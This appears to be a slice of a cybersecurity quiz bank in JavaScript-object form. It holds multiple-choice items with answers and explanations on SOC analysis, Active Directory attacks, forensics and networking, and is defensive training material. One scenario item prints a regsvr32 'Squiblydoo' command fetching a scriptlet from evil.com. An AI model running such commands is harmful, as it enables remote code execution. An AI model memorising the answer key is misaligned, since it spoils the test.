  {id:325,cat:"soc_l2",diff:"advanced",q:"What is the Kerberos 'S4U2Self' extension used for by attackers?",opts:["Service requesting a TGS for another service on behalf of a user","A service requesting a service ticket for itself impersonating any user — enables privilege escalation via Constrained Delegation","Forging cross-domain trust tickets","Requesting TGTs without pre-authentication"],ans:1,exp:"S4U2Self lets a service request a service ticket for any user (even Domain Admin) to itself. Combined with Constrained Delegation, it enables full impersonation of privileged users."},
  {id:326,cat:"soc_l2",diff:"advanced",q:"What does 'Resource-Based Constrained Delegation' (RBCD) abuse enable?",opts:["Reading resources from any domain joined machine","Writing the msDS-AllowedToActOnBehalfOfOtherIdentity attribute to impersonate any user to a target service","Granting read access to the NTDS.dit file","Bypassing Kerberos entirely via NTLM relay"],ans:1,exp:"RBCD abuse: if you have write access to a computer object's msDS-AllowedToActOnBehalfOfOtherIdentity, you can configure it to allow a controlled computer to impersonate any user to that machine."},
  {id:327,cat:"soc_l2",diff:"advanced",q:"What is the purpose of the 'lsadump::dcsync' Mimikatz command?",opts:["Dump LSA secrets from the registry","Use AD replication to request password hashes from a DC without running code on it","Dump credentials from LSASS memory directly","Export the entire NTDS.dit database"],ans:1,exp:"lsadump::dcsync abuses AD replication APIs to pull account hashes from the DC over the network — no code runs on the DC. Requires Replicating Directory Changes rights."},
  {id:328,cat:"soc_l2",diff:"advanced",q:"What is an NTFS alternate data stream (ADS) used for by attackers?",opts:["Hiding files in filesystem metadata streams — malware stored in ADS is invisible to normal dir listings","Storing large files in compressed chunks","Encrypting files using NTFS-native encryption","Bypassing file permissions via metadata access"],ans:0,exp:"ADS stores data in file metadata streams (file.txt:payload.exe). Normal directory listings don't show ADS content. Used to hide malware or exfiltrate data covertly."},
  {id:329,cat:"soc_l2",diff:"advanced",q:"What is a WMI event subscription used for in persistence?",opts:["Monitoring hardware health","Triggering malicious code execution based on system events (process creation, time) — survives reboots","Remotely querying system information","Automating software deployment"],ans:1,exp:"WMI event subscriptions (T1546.003) bind scripts to system events. They persist across reboots in the WMI repository — not visible in normal startup locations."},
  {id:330,cat:"soc_l2",diff:"advanced",q:"What is a 'Pass-the-Certificate' attack?",opts:["Stealing TLS client certs to access web applications","Using a stolen or forged AD certificate to authenticate to LDAP and obtain an NTLM hash via PKINIT","Exporting a DC's SSL certificate to decrypt traffic","Cloning a domain code-signing certificate"],ans:1,exp:"Pass-the-Certificate uses a stolen AD user certificate (via shadow credentials or ADCS abuse) to authenticate via Kerberos PKINIT, obtaining a TGT and then NTLM hash."},
  {id:331,cat:"soc_l2",diff:"advanced",q:"What is NTLM authentication's main weakness attackers exploit?",opts:["It only supports 56-bit keys","Hashes can be captured and relayed or cracked — no mutual authentication, vulnerable to MITM and relay attacks","It is disabled by default after Windows 7","It doesn't support domain authentication"],ans:1,exp:"NTLM lacks mutual authentication and uses challenge-response with a crackable hash. Attackers capture hashes via Responder/LLMNR and relay them (ntlmrelayx) or crack offline."},
  {id:332,cat:"soc_l2",diff:"advanced",q:"What is the '$MFT' in NTFS forensics?",opts:["Master File Tree — stores active network connections","Master File Table — metadata record for every file on the volume — critical forensic artifact","Mirror File Transfer — redundancy mechanism","Managed File Tag — file classification system"],ans:1,exp:"The $MFT contains a record for every file/directory on the NTFS volume: timestamps, size, permissions, data locations. Forensics tool even if files are deleted — records remain until overwritten."},

  // ── SCENARIO: SOC L1 ADVANCED ──
  {id:333,cat:"soc_l1",diff:"advanced",q:"SCENARIO: At 02:15 you see: 1) VPN login from Romania for user jsmith. 2) Same user logged in via SSO from New York 12 mins earlier. 3) jsmith is on-call but not rostered for tonight. What is your response?",opts:["Log it and inform jsmith in the morning","Immediately suspend jsmith's VPN and SSO session — impossible travel + unusual hours = likely credential compromise","Send jsmith an email asking to confirm the login","Wait for a second alert before acting"],ans:1,exp:"Impossible travel (NY to Romania in 12 mins) + off-hours = textbook compromised credential indicator. Suspend both sessions, reset password, notify security leadership, begin IR."},
  {id:334,cat:"soc_l1",diff:"advanced",q:"SCENARIO: SIEM fires: 'regsvr32.exe /s /n /u /i:http://evil.com/sc.sct scrobj.dll'. No file was dropped. What happened?",opts:["Normal COM object registration","Squiblydoo (T1218.010) — regsvr32 fetching and executing a scriptlet from the internet without touching disk","A signed DLL side-loading attack","Windows Defender running a code scan"],ans:1,exp:"Squiblydoo: regsvr32 fetches a .sct script from a URL via /i: and executes it — no file hits disk, bypasses AppLocker. Should never be seen with external URLs in production."},
  {id:335,cat:"soc_l1",diff:"advanced",q:"SCENARIO: EDR shows rundll32.exe loading a DLL from %APPDATA%\\Roaming\\[random8chars].dll then making outbound HTTPS connection. What ATT&CK technique is this?",opts:["T1105 – Ingress Tool Transfer","T1218.011 – Rundll32 proxy execution for defense evasion and C2","T1053 – Scheduled Task","T1134 – Token Impersonation"],ans:1,exp:"rundll32.exe loading a DLL from Roaming and making C2 connections = T1218.011 (Signed Binary Proxy Execution via Rundll32). Attackers abuse rundll32 to evade unsigned code restrictions."},
  {id:336,cat:"soc_l1",diff:"advanced",q:"SCENARIO: User received an email with a .lnk file disguised as a PDF icon. Clicking it ran: 'cmd.exe /c powershell -w hidden -enc [payload]'. What is the initial access technique?",opts:["T1566.001 – Spearphishing Attachment via Word document","T1566.001 – Spearphishing Attachment using a malicious .lnk file as the delivery mechanism","T1190 – Exploit Public-Facing Application","T1078 – Valid Accounts"],ans:1,exp:".lnk file in email attachment = T1566.001 (Phishing with Attachment). .lnk files can execute arbitrary commands on double-click — classic delivery mechanism for PowerShell stagers."},
  {id:337,cat:"soc_l1",diff:"advanced",q:"SCENARIO: A Sigma rule for 'cmd.exe spawned by Office application' fires on the same host every day at 08:47, always the same command. What do you do?",opts:["Escalate every instance as a new incident","Investigate once: if benign (legitimate macro/process), whitelist the specific hash+parent+time combo in the rule to reduce noise","Disable the rule — it's clearly a false positive","Ignore recurring alerts from the same host"],ans:1,exp:"Daily same-pattern false positive: investigate once, verify benign, then tune the rule with specific conditions (hash, parent, time window). Don't disable — tuning preserves true positive detection."},

  // ── SCENARIO: SOC L2 ADVANCED B3 ──
  {id:338,cat:"soc_l2",diff:"advanced",q:"SCENARIO: Threat hunt finds: host A has 3 Chrome processes with no parent, CPU at 95%, and makes repeated POST requests to 3 different cloud storage APIs at night. No user is logged in. What is this?",opts:["Chrome background update process","Cryptominer or data exfiltration — orphaned processes, high CPU, and off-hours cloud uploads are strong indicators","A legitimate cloud backup application","Windows Defender cloud sample submission"],ans:1,exp:"Orphaned high-CPU Chrome processes making off-hours cloud API POSTs = cryptominer (CPU) or data exfiltration (cloud storage). Isolate, capture processes, examine what data is being sent."},
  {id:339,cat:"soc_l2",diff:"advanced",q:"SCENARIO: You find a scheduled task: Name='MicrosoftEdgeUpdateTaskMachineUA', Action='wscript C:\\ProgramData\\config.vbs', RunAs=SYSTEM. Why is this suspicious?",opts:["Microsoft Edge uses SYSTEM tasks for updates","The action runs a VBScript from ProgramData — not a legitimate Edge update mechanism. Edge updates don't run vbs files.","Scheduled tasks always run as SYSTEM","ProgramData is a standard location for Microsoft updates"],ans:1,exp:"Legitimate Edge update tasks run signed Microsoft binaries. A task named to mimic Edge but running a .vbs from ProgramData = masquerading persistence (T1036.004). Investigate the VBS content."},
  {id:340,cat:"soc_l2",diff:"advanced",q:"SCENARIO: During IR you find the attacker used 'nltest /dclist:' and 'net group \"Domain Admins\" /domain' before lateral movement. What phase is this?",opts:["Initial Access","Privilege Escalation","Discovery and Reconnaissance (TA0007) — enumerating domain structure before moving laterally","Lateral Movement"],ans:2,exp:"nltest + net group queries = T1018 (Remote System Discovery) + T1069 (Permission Groups Discovery) = TA0007 Discovery phase. Attacker mapping the domain before lateral movement."},
  {id:341,cat:"soc_l2",diff:"advanced",q:"SCENARIO: Exchange server shows: a new transport rule forwarding all email from CEO to external@proton.me. The rule was created 3 weeks ago. What happened?",opts:["IT configured automatic email backup","Email forwarding rule set by attacker for persistent access to CEO's email — a BEC or espionage technique (T1114.003)","A legitimate email client synchronization feature","The CEO configured personal backup email"],ans:1,exp:"Hidden transport rules silently forwarding email = T1114.003 (Email Forwarding Rule). Attacker gained access 3 weeks ago, set up persistence for espionage. Remove rule, revoke sessions, reset credentials."},
  {id:342,cat:"soc_l2",diff:"advanced",q:"SCENARIO: Memory analysis shows svchost.exe with PID 4312 has loaded a DLL: 'C:\\Windows\\System32\\rasauto.dll'. VirusTotal shows this DLL hash has 0/70 detections but was compiled 2 hours ago. What is concerning?",opts:["The DLL is legitimate since it has 0 detections","Recently compiled DLL with 0 detections in a system path = likely a custom implant not yet in AV databases. The compilation timestamp is the red flag.","VirusTotal analysis is unreliable for system DLLs","0 detections confirms the file is safe"],ans:1,exp:"Custom malware = 0 AV detections by design. Fresh compilation timestamp in a system path = sophisticated implant. Behavioral analysis, sandbox, and memory forensics are needed — not AV."},

  // ── EXTRA MIXED QUESTIONS ──
  {id:343,cat:"networking",diff:"basic",q:"What does UDP stand for?",opts:["Universal Data Protocol","User Datagram Protocol","Unified Direct Protocol","Unreliable Data Package"],ans:1,exp:"UDP (User Datagram Protocol) is a connectionless transport protocol — no handshake, no guaranteed delivery. Faster than TCP. Used for DNS, DHCP, VoIP, streaming."},
  {id:344,cat:"networking",diff:"basic",q:"What is the function of a router?",opts:["Forward frames using MAC addresses","Route packets between different networks using IP addresses","Assign MAC addresses to devices","Filter traffic based on content"],ans:1,exp:"A router forwards packets between networks at Layer 3 using IP routing tables. It connects different subnets and performs NAT at network edges."},
  {id:345,cat:"networking",diff:"intermediate",q:"What is a subnet mask's purpose?",opts:["Encrypts the IP address portion","Identifies which part of an IP address is the network vs host portion","Assigns the default gateway","Limits the TTL of packets"],ans:1,exp:"A subnet mask distinguishes the network portion from the host portion of an IP address, determining which devices are on the same local network."},
  {id:346,cat:"networking",diff:"intermediate",q:"What is a collision domain?",opts:["Network segment with duplicate IPs","Group of devices where simultaneous transmission causes packet collision","A VLAN misconfiguration issue","Two devices with the same MAC address"],ans:1,exp:"A collision domain is a segment where packets can collide. Switches create separate collision domains per port. Hubs share one collision domain."},
  {id:347,cat:"cybersecurity",diff:"basic",q:"What is a security policy?",opts:["A list of installed security software","Formal rules defining how an organization protects its assets and handles security incidents","A firewall rule configuration","A vulnerability scan report"],ans:1,exp:"A security policy is formal documentation of rules, responsibilities, and standards for protecting information systems and responding to incidents."},
  {id:348,cat:"cybersecurity",diff:"basic",q:"What does 'patch management' involve?",opts:["Installing network patches for performance","Systematically applying software updates that fix security vulnerabilities","Managing employee access patches","Updating firewall rule sets"],ans:1,exp:"Patch management tracks, tests, and deploys software updates fixing security vulnerabilities. Unpatched systems are a leading cause of breaches."},
  {id:349,cat:"cybersecurity",diff:"intermediate",q:"What is SAST used for in development?",opts:["Runtime application monitoring","Analyzing source code or binaries for vulnerabilities without executing the application","Scanning network traffic for attacks","Testing APIs for injection flaws"],ans:1,exp:"SAST (Static Application Security Testing) analyzes source code, bytecode, or binaries for security flaws during development — without running the application."},
  {id:350,cat:"cybersecurity",diff:"intermediate",q:"What is DAST used for?",opts:["Analyzing source code without execution","Testing a running application by sending malicious inputs to find runtime vulnerabilities","Scanning infrastructure for misconfigurations","Code review for security flaws"],ans:1,exp:"DAST (Dynamic Application Security Testing) tests running applications by injecting malicious inputs — simulates real attacks to find runtime vulnerabilities."},
  {id:351,cat:"soc_l1",diff:"basic",q:"What is the purpose of a CSIRT?",opts:["A team managing network infrastructure","A dedicated team that coordinates response to cybersecurity incidents","A compliance audit team","A penetration testing group"],ans:1,exp:"CSIRT (Computer Security Incident Response Team) coordinates incident detection, analysis, containment, and recovery. May be internal or external."},
  {id:352,cat:"soc_l1",diff:"basic",q:"What is 'chain of custody' in digital forensics?",opts:["The escalation path for incidents","Documentation proving evidence was collected properly and not tampered with from collection to court","Ownership of security tools","The process of transferring an incident between analysts"],ans:1,exp:"Chain of custody documents who handled evidence, when, and how — proving it wasn't tampered with. Critical for legal proceedings and disciplinary action."},
  {id:353,cat:"soc_l1",diff:"intermediate",q:"What does Windows Event ID 4776 with Status 0xC000006A indicate?",opts:["Account not found","Wrong password provided for NTLM authentication","Account locked out","Pre-authentication failed"],ans:1,exp:"Event 4776 with status 0xC000006A = wrong password. 0xC0000064 = user doesn't exist. 0xC0000234 = account locked. These status codes are critical for distinguishing attack types."},
  {id:354,cat:"soc_l1",diff:"intermediate",q:"SCENARIO: User reports browser showing 'Your connection is not private' for internal intranet site every day. Security team finds an intermediate cert signed by an unknown CA. What is this?",opts:["Certificate expiry requiring renewal","Possible SSL inspection proxy intercepting HTTPS traffic — legitimate (corporate DLP) or malicious MITM","A misconfigured web server","A browser bug affecting HTTPS validation"],ans:1,exp:"Unknown intermediate CA for internal site = SSL inspection (corporate proxy decrypting traffic) OR a malicious MITM. Verify the CA with IT — if unauthorized, it's a serious security incident."},
  {id:355,cat:"soc_l2",diff:"intermediate",q:"What is the 'LOLBAS' project?",opts:["A Linux offensive living-off-the-land catalog","A catalog of Windows binaries, scripts, and libraries that can be used for malicious purposes (Living Off The Land Binaries and Scripts)","A database of malware families","A collection of Sigma detection rules"],ans:1,exp:"LOLBAS (lolbas-project.github.io) catalogs Windows binaries/scripts abusable for execution, download, lateral movement, and evasion. Essential reference for detection and hunting."},
  {id:356,cat:"soc_l2",diff:"intermediate",q:"What is the goal of threat modeling?",opts:["Training SOC analysts on attack techniques","Systematically identifying threats, attack vectors, and countermeasures for a system before it's deployed","Writing detection rules for known malware","Conducting red team exercises"],ans:1,exp:"Threat modeling (STRIDE, PASTA, DREAD) identifies threats, assets, attack paths, and controls during design — fixing security cheaper than post-deployment."},
  {id:357,cat:"soc_l2",diff:"advanced",q:"What is Kerberos unconstrained delegation abuse?",opts:["Requesting any TGS without credentials","When an account has unconstrained delegation, any user's TGT is cached on that system when they authenticate to it — attacker steals the TGT from memory","Forging delegation certificates","Setting unconstrained delegation to gain KRBTGT hash"],ans:1,exp:"Unconstrained delegation caches TGTs of authenticating users. If DC authenticates to the system (forced via PrinterBug/SpoolSample), its TGT is cached — giving attacker a DC TGT."},
  {id:358,cat:"soc_l2",diff:"advanced",q:"What is the SpoolSample/PrinterBug technique used for?",opts:["Exploiting Print Spooler for local privilege escalation","Coercing a domain controller to authenticate to an attacker-controlled host via the MS-RPRN print protocol — capturing its TGT","Abusing print drivers for BYOVD attacks","Intercepting print jobs containing sensitive data"],ans:1,exp:"SpoolSample forces a DC to authenticate to an attacker's host via MS-RPRN. Combined with unconstrained delegation, the DC's TGT is captured — enabling domain compromise."},
  {id:359,cat:"soc_l2",diff:"advanced",q:"What is a 'living off trusted sites' (LOTS) attack?",opts:["Using cloud storage to exfiltrate data","Hosting malware on trusted platforms (GitHub, Dropbox, OneDrive) to bypass domain reputation controls","Exploiting a trusted third-party vendor's systems","Mimicking traffic patterns of trusted internal services"],ans:1,exp:"LOTS hosts payloads on trusted platforms (GitHub releases, Pastebin, OneDrive) to bypass URL reputation filtering — the domain is trusted by default."},
  {id:360,cat:"soc_l2",diff:"advanced",q:"What is the 'Coerce and Relay' attack chain?",opts:["Phishing then NTLM relay","Using a coercion technique (PrinterBug, PetitPotam) to force authentication from a high-privilege account then relay it to gain unauthorized access","Brute-forcing then relaying the hash","Social engineering then NTLM capture"],ans:1,exp:"Coerce (PrinterBug/PetitPotam) forces a DC/server to authenticate to the attacker. Relay (ntlmrelayx) forwards the auth to LDAP/SMB to create accounts or dump secrets."},
  {id:361,cat:"networking",diff:"advanced",q:"What does PIM-SM do in multicast routing?",opts:["Encrypts multicast traffic","Protocol Independent Multicast Sparse Mode — builds multicast distribution trees using a Rendezvous Point","Manages multicast group membership on local segments","Assigns multicast IPs to group members"],ans:1,exp:"PIM-SM routes multicast traffic efficiently using a Rendezvous Point (RP) for sparse group members. Devices join multicast trees on demand, not flooding everywhere."},
  {id:362,cat:"networking",diff:"advanced",q:"What is BFD (Bidirectional Forwarding Detection)?",opts:["A firewall detection protocol","A sub-second failure detection protocol for routing protocols like BGP and OSPF","A link layer encryption protocol","A traffic engineering protocol for MPLS"],ans:1,exp:"BFD detects link/path failures in milliseconds — faster than routing protocol timers. Used with BGP, OSPF, IS-IS to trigger rapid convergence."},
  {id:363,cat:"cybersecurity",diff:"intermediate",q:"What is the principle of 'separation of duties'?",opts:["Physical separation of security staff","No single person has complete control over a critical process — requires multiple parties for sensitive actions","Separating dev and production environments","Isolating security tools from business systems"],ans:1,exp:"Separation of duties prevents fraud: e.g., the person who approves payments can't also make them. Reduces insider threat and error risk."},
  {id:364,cat:"cybersecurity",diff:"intermediate",q:"What is a tabletop exercise?",opts:["A physical red team assessment","A discussion-based simulation of an incident to test IR plans without real systems being affected","A network penetration test","A compliance audit exercise"],ans:1,exp:"A tabletop exercise walks an IR team through a simulated scenario (ransomware, breach) using discussion — tests plans, identifies gaps, trains staff without real impact."},
  {id:365,cat:"soc_l1",diff:"intermediate",q:"What is the purpose of sandboxing a suspicious file?",opts:["Permanently isolating it from the network","Executing it in an isolated environment to observe behavior safely without risk to production systems","Encrypting it for secure storage","Sending it to AV vendor for signature creation"],ans:1,exp:"Sandboxes (Cuckoo, Any.run, Hybrid Analysis) execute suspicious files in isolated VMs, recording all behavior: network calls, file writes, process creation, registry changes."},
  {id:366,cat:"soc_l1",diff:"intermediate",q:"What does the LogonType 5 in Windows Event 4624 indicate?",opts:["Interactive desktop login","Service account logon — a service starting using a service account","Network file share access","RDP connection"],ans:1,exp:"LogonType 5 = Service logon. Services start using their configured account. Unexpected LogonType 5 for privileged accounts at unusual times is suspicious."},
  {id:367,cat:"soc_l2",diff:"intermediate",q:"What is the purpose of C2 (Command and Control) infrastructure?",opts:["Internal IT management servers","Attacker-controlled servers communicating with compromised hosts to send commands and receive data","A security monitoring system","A legitimate remote administration framework"],ans:1,exp:"C2 infrastructure lets attackers issue commands to compromised hosts, receive stolen data, and push additional payloads — all while appearing as normal network traffic."},
  {id:368,cat:"soc_l2",diff:"intermediate",q:"What is 'living off the land' in the context of persistence?",opts:["Using third-party tools for persistence","Using OS-native features (WMI subscriptions, scheduled tasks, registry run keys) for persistence without external tools","Storing malware in cloud storage","Using fileless malware for initial access only"],ans:1,exp:"LotL persistence uses OS-native mechanisms — no external tools to detect. WMI subscriptions, scheduled tasks, startup folder, registry run keys — all legitimate features abused."},
  {id:369,cat:"soc_l2",diff:"advanced",q:"What is PetitPotam and what attack does it enable?",opts:["A tool for stealing Kerberos tickets from memory","A coercion technique forcing Windows hosts to authenticate via NTLM to an attacker — used to relay to ADCS and obtain a domain controller certificate","A BYOVD tool for disabling AV","A lateral movement technique via SMB"],ans:1,exp:"PetitPotam coerces NTLM authentication from Windows hosts (including DCs) via MS-EFSRPC. Relayed to ADCS (ESC8), it yields a DC certificate enabling domain admin."},
  {id:370,cat:"soc_l2",diff:"advanced",q:"What is a Silver Ticket's advantage over a Golden Ticket for an attacker?",opts:["It provides domain-wide access unlike Golden","It doesn't require the KRBTGT hash — just the service account hash — and never contacts the KDC so it's harder to detect","It lasts longer than Golden Tickets","It bypasses Kerberos entirely"],ans:1,exp:"Silver Ticket: forged from service account hash, no KDC contact = no 4769/4770 events on DC. Much harder to detect than Golden Tickets which interact with the KDC."},
  {id:371,cat:"soc_l1",diff:"basic",q:"What is meant by 'IOC enrichment' in SOC?",opts:["Adding more IOCs to a threat feed","Adding context (geolocation, threat actor, malware family, first seen) to a raw IOC to prioritize investigation","Encrypting IOC feeds for distribution","Sharing IOCs with external partners"],ans:1,exp:"IOC enrichment adds context: who's using this IP (threat actor), what malware, geolocation, first seen — helping analysts prioritize. Tools: VirusTotal, MISP, ThreatConnect."},
  {id:372,cat:"soc_l1",diff:"basic",q:"What Windows log records failed and successful logons?",opts:["System log","Application log","Security log","Setup log"],ans:2,exp:"The Windows Security Event log records logon events (4624, 4625), account changes (4720, 4728), privilege use (4672), and audit log clearing (1102)."},
  {id:373,cat:"cybersecurity",diff:"intermediate",q:"What is a confused deputy problem?",opts:["A misconfigured admin account","An authority gap where a trusted program is tricked into misusing its privileges on behalf of a less-privileged attacker","A database privilege escalation","A social engineering technique targeting helpdesks"],ans:1,exp:"Confused deputy: a trusted program with authority is manipulated by a less-privileged attacker to perform actions the attacker couldn't directly perform. CSRF is a web example."},
  {id:374,cat:"cybersecurity",diff:"advanced",q:"What is a format string vulnerability?",opts:["SQL injection via formatted data","Passing user input as the format string in printf-style functions — enables arbitrary memory read/write","A buffer overflow via string concatenation","Template injection in web frameworks"],ans:1,exp:"If user input is passed directly as printf's format string (printf(userinput) vs printf(\"%s\",userinput)), attackers use %x/%n to read memory or write arbitrary values."},
  {id:375,cat:"soc_l2",diff:"advanced",q:"SCENARIO: You find Event 4662 on a DC — Object Type: domainDNS, Access: DS-Replication-Get-Changes-All — for a standard user account. What is this?",opts:["Normal AD health check operation","DCSync privilege abuse — this account now has full DC replication rights and can dump all password hashes","Standard domain join operation","LDAP query for user enumeration"],ans:1,exp:"DS-Replication-Get-Changes-All on domainDNS object for non-DC = an account was granted full DC replication rights. This enables DCSync to dump all password hashes. Revoke rights immediately."},
  {id:376,cat:"networking",diff:"intermediate",q:"What is the purpose of IGMP?",opts:["Encrypt multicast traffic","Manage multicast group membership between hosts and local routers","Assign multicast IP addresses","Route multicast between sites"],ans:1,exp:"IGMP (Internet Group Management Protocol) allows hosts to join/leave multicast groups and informs local routers of group membership."},
  {id:377,cat:"networking",diff:"basic",q:"What is the well-known port for SMTP?",opts:["25","110","143","587"],ans:0,exp:"SMTP uses port 25 for server-to-server relay. Port 587 is for client submission (with auth). Port 465 is SMTPS (legacy SSL)."},
  {id:378,cat:"cybersecurity",diff:"basic",q:"What does 'risk appetite' mean?",opts:["How much spending an organization allocates to security","The level of risk an organization is willing to accept in pursuit of its objectives","The number of vulnerabilities tolerated before patching","How frequently security assessments occur"],ans:1,exp:"Risk appetite defines how much risk leadership is willing to accept. It guides security investment decisions and acceptable residual risk levels."},
  {id:379,cat:"soc_l1",diff:"intermediate",q:"What does LogonType 3 combined with Event 5140 (network share accessed) indicate?",opts:["A user mapped a network drive","Lateral movement via SMB — a remote host accessed a file share using network authentication","Normal domain authentication","A backup job accessing file shares"],ans:1,exp:"LogonType 3 (network) + Event 5140 (share access) from an unexpected source host = lateral movement via SMB. Attacker accessing C$ or admin shares is a classic pattern."},
  {id:380,cat:"soc_l2",diff:"advanced",q:"What does the Amcache.hve forensic artifact prove that the Prefetch doesn't?",opts:["Execution time of programs","File existence on disk — records SHA1 hash of executables even if since deleted","Network connections made by executables","DLLs loaded by executables"],ans:1,exp:"Amcache records the SHA1 hash of executables that the OS interacted with. Even if the file is deleted, the hash remains in Amcache — proof the file existed and was recognized by Windows."},
  {id:381,cat:"soc_l2",diff:"intermediate",q:"What does Sysmon Event ID 7 record?",opts:["Process creation","Image (DLL) loaded by a process — enables detection of DLL injection and sideloading","Network connection initiated","Registry key modified"],ans:1,exp:"Sysmon Event 7 = ImageLoad. Records every DLL loaded by each process including the DLL's path, signature, and hash. Detects DLL injection (unexpected DLLs in system processes) and sideloading."},
  {id:382,cat:"soc_l2",diff:"advanced",q:"What is the purpose of MITRE SHIELD (now D3FEND)?",opts:["An offensive TTPs knowledge base","Active defense techniques that can deceive, deny, or detect attackers","A vulnerability scoring system","A compliance mapping framework"],ans:1,exp:"MITRE SHIELD (now merged into D3FEND) catalogs active defense techniques: deception (honeytokens, fake credentials), denial, detection, disruption — making attackers' work harder."},
  {id:383,cat:"cybersecurity",diff:"advanced",q:"What is heap feng shui?",opts:["Heap spray variant using random allocation","Carefully shaping heap memory layout before triggering a vulnerability to ensure reliable exploitation","Analyzing heap allocations to detect UAF","A technique for heap overflow in embedded systems"],ans:1,exp:"Heap feng shui shapes the heap allocator's state — placing objects at predictable offsets so that a vulnerability (UAF, overflow) reliably hits attacker-controlled data."},
  {id:384,cat:"soc_l1",diff:"advanced",q:"SCENARIO: Analyst notices DNS queries from WKSTN-10 for 'update.windows-securi.com' — typosquatting Windows Update. WKSTN-10 also has Event 4688 for 'svchost.exe -k netsvc' with parent being 'powershell.exe'. What is the kill chain?",opts:["Legitimate Windows Update process","PowerShell downloaded and executed a fake update malware (T1036 – Masquerading) communicating with a typosquat C2","A Windows Defender update check","A misconfigured WSUS client"],ans:1,exp:"powershell.exe → svchost.exe (unusual parent) + typosquat C2 domain = malware masquerading as a Windows service. T1036 masquerading + T1071 C2. Isolate and investigate."},
  {id:385,cat:"soc_l2",diff:"advanced",q:"What does 'assumed breach' mean as a security philosophy?",opts:["Assuming all patches will fail","Operating as if attackers are already inside the network — designing controls to detect and limit lateral movement","Assuming breaches are inevitable so abandoning perimeter security","A zero-trust framework for cloud only"],ans:1,exp:"Assumed breach designs security assuming the perimeter has already been compromised. Focus shifts to detection, segmentation, and limiting attacker movement and impact inside."},
  {id:386,cat:"networking",diff:"advanced",q:"What is OSPF LSA flooding and why is it a security concern?",opts:["Flooding routes into OSPF to saturate routing tables","A mechanism distributing link-state advertisements — attackers inject false LSAs to redirect traffic through malicious paths","A DoS technique exhausting OSPF neighbor relationships","A multicast flooding attack using OSPF groups"],ans:1,exp:"LSA flooding distributes routing information. Unauthenticated OSPF allows attackers to inject false LSAs, creating black holes or redirecting traffic through attacker-controlled hops."},
  {id:387,cat:"cybersecurity",diff:"intermediate",q:"What is SOAR's role in alert enrichment?",opts:["Manually enriching alerts with analyst notes","Automatically adding threat intel context (WHOIS, VirusTotal, geolocation) to alerts before analyst review","Blocking IPs based on alert severity","Generating weekly threat reports"],ans:1,exp:"SOAR auto-enriches alerts: querying VirusTotal for file hashes, WHOIS for IPs, threat intel platforms for IOCs — giving analysts full context on arrival."},
  {id:388,cat:"soc_l1",diff:"intermediate",q:"What is the purpose of incident severity classification?",opts:["Determine financial cost of an incident","Prioritize response resources — higher severity = faster response, more resources, escalation","A compliance reporting requirement only","Determine which regulatory body to notify"],ans:1,exp:"Severity classification (P1–P4 or Critical/High/Medium/Low) determines response speed, resource allocation, escalation path, and communication requirements."},
  {id:389,cat:"soc_l2",diff:"intermediate",q:"What is a DNS sinkhole used for?",opts:["Blocking all DNS traffic","Redirecting known malicious domains to a controlled IP to neutralize C2 and identify infected hosts","Replacing the internal DNS server","Logging all internal DNS queries"],ans:1,exp:"DNS sinkholes redirect malicious domain resolutions to a controlled IP. Malware C2 fails — and the sinkhole log identifies all infected hosts that queried the domain."},
  {id:390,cat:"soc_l2",diff:"advanced",q:"What is the key forensic difference between 'dllhost.exe' and 'rundll32.exe' as malware hosts?",opts:["dllhost is for 32-bit; rundll32 is for 64-bit","Both legitimately host COM objects/DLLs but are heavily abused — rundll32 is detectable via command-line args; dllhost COM hijacking leaves minimal command-line evidence","dllhost always logs its loaded DLL; rundll32 never does","They are identical in behavior and detection"],ans:1,exp:"rundll32 passes the DLL in args (visible in Event 4688/Sysmon 1). dllhost runs COM objects from registry CLSIDs — COM hijacking modifies HKCU registry keys leaving less obvious evidence."},
  {id:391,cat:"soc_l1",diff:"basic",q:"What does 'data classification' help a SOC prioritize?",opts:["Network bandwidth allocation","Which assets and data need the strongest protections and fastest response if breached","Staff seniority levels","Security tool licensing"],ans:1,exp:"Data classification (public, internal, confidential, secret) tells the SOC which data matters most. A breach of classified data triggers faster, higher-priority response than public data."},
  {id:392,cat:"soc_l1",diff:"basic",q:"What is the difference between a threat and a risk?",opts:["They are synonyms","Threat = potential event; Risk = likelihood × impact of that threat materializing","Risk is always financial; threat is always technical","Threat is internal; risk is external"],ans:1,exp:"Threat: something that could cause harm (malware, attacker). Risk = threat × vulnerability × impact. Risk is the measured chance of harm occurring."},
  {id:393,cat:"cybersecurity",diff:"basic",q:"What is network segmentation's primary security benefit?",opts:["Faster network speeds","Limits blast radius — breach in one segment can't directly reach others","Reduces hardware costs","Provides encryption between segments"],ans:1,exp:"Segmentation limits lateral movement. A compromised workstation can't directly reach OT systems, databases, or domain controllers in a well-segmented network."},
  {id:394,cat:"cybersecurity",diff:"intermediate",q:"What is a purple team exercise designed to test?",opts:["Attacker breach simulation only","Whether blue team detections fire correctly against red team ATT&CK technique execution","Physical security controls","Executive response to a breach notification"],ans:1,exp:"Purple teaming: red team executes specific ATT&CK techniques; blue team validates whether detections fire. Together they close detection gaps systematically."},
  {id:395,cat:"networking",diff:"intermediate",q:"What is a wireless evil twin attack?",opts:["Cloning an internal DNS server","A rogue AP broadcasting the same SSID as a legitimate AP to intercept client traffic","Injecting frames into a WPA2 network","Deauthenticating clients from a legitimate AP"],ans:1,exp:"Evil twin: identical SSID as legitimate AP. Devices auto-connect — attacker performs MITM. Common in public WiFi attacks."},
  {id:396,cat:"soc_l2",diff:"intermediate",q:"What is the 'Parent Process Anomaly' detection technique?",opts:["Detecting processes with no children","Flagging processes with unexpected parents — e.g., Word spawning PowerShell","Detecting orphaned processes after a crash","Monitoring for SYSTEM-owned processes with user parents"],ans:1,exp:"Parent process anomalies: Office apps spawning cmd/PowerShell, svchost spawned by a user process, explorer spawning PowerShell with encoded commands. Key behavioral detection."},
  {id:397,cat:"soc_l2",diff:"advanced",q:"What is a hardware security module (HSM) used for?",opts:["Network traffic encryption acceleration","A tamper-resistant device for generating, storing, and using cryptographic keys securely","A hardware firewall appliance","Secure boot verification on endpoints"],ans:1,exp:"HSMs securely generate and store cryptographic keys. Private keys never leave the HSM in plaintext. Used for CA root keys, PKI, payment processing, and key management."},
  {id:398,cat:"cybersecurity",diff:"advanced",q:"What is a JWT (JSON Web Token) attack surface?",opts:["JWT SQL injection via JSON fields","Algorithm confusion (none/RS256→HS256), weak secrets for HMAC, and missing signature validation enabling token forgery","Timing attack on JWT signature verification","Session fixation via JWT replay"],ans:1,exp:"JWT attacks: 'alg:none' bypasses signature; RS256→HS256 confusion uses public key as HMAC secret; weak HS256 secrets allow offline cracking; missing validation skips all checks."},
